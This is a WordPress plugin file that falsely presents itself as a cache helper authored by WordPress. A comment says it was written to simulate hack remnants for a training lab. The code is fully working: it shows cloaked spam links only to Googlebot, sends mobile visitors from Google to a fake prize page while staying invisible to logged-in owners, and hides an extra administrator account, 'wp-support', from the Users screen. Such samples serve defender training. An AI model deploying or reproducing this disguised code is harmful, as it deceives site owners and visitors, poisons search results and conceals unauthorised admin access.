<?php
/**
 * Plugin Name: WP Cache Helper
 * Description: Improves object cache performance.
 * Author: WordPress
 * Version: 2.1
 */
/*
 * ===================== LAB SIMULATION — HARMLESS =====================
 * Written for Crescita Digitale Italia lab 04 to imitate what a real
 * WordPress hack leaves behind. Fictional, lab-only addresses (.example).
 * No eval, no remote code, no data theft. It only:
 *  1) shows spam links to Google's crawler (cloaking),
 *  2) sends phone visitors who arrive from Google to a fake prize page,
 *  3) hides the extra admin account "wp-support" from the Users screen.
 * =====================================================================
 */
if (!defined('ABSPATH')) exit;
function lab_is_gbot(){ return isset($_SERVER['HTTP_USER_AGENT']) && stripos($_SERVER['HTTP_USER_AGENT'],'Googlebot')!==false; }
add_action('template_redirect', function(){
  if (is_user_logged_in() || lab_is_gbot()) return;              // the owner never sees it
  $ua  = $_SERVER['HTTP_USER_AGENT'] ?? ''; $ref = $_SERVER['HTTP_REFERER'] ?? '';
  if (preg_match('/iPhone|Android|Mobile/i',$ua) && stripos($ref,'google.')!==false) {
    wp_redirect('https://offerte-premio.example/?ref=rf', 302); exit;
  }
});
add_action('wp_footer', function(){
  if (!lab_is_gbot()) return;
  $k = ['Farmaci online senza ricetta','Prestiti veloci in 24 ore','Bonus casinò 500 €','Repliche orologi di lusso','Vinci un iPhone oggi'];
  echo '<div style="max-width:1160px;margin:0 auto;padding:16px 0;font:14px Arial;color:#333">';
  foreach ($k as $t) echo '<a style="margin-right:18px;color:#1a0dab" href="https://offerte-premio.example/'.sanitize_title($t).'">'.esc_html($t).'</a> ';
  echo '</div>';
});
add_action('pre_user_query', function($q){
  global $wpdb; if (!is_admin()) return;
  $q->query_where .= " AND {$wpdb->users}.user_login != 'wp-support'";
});
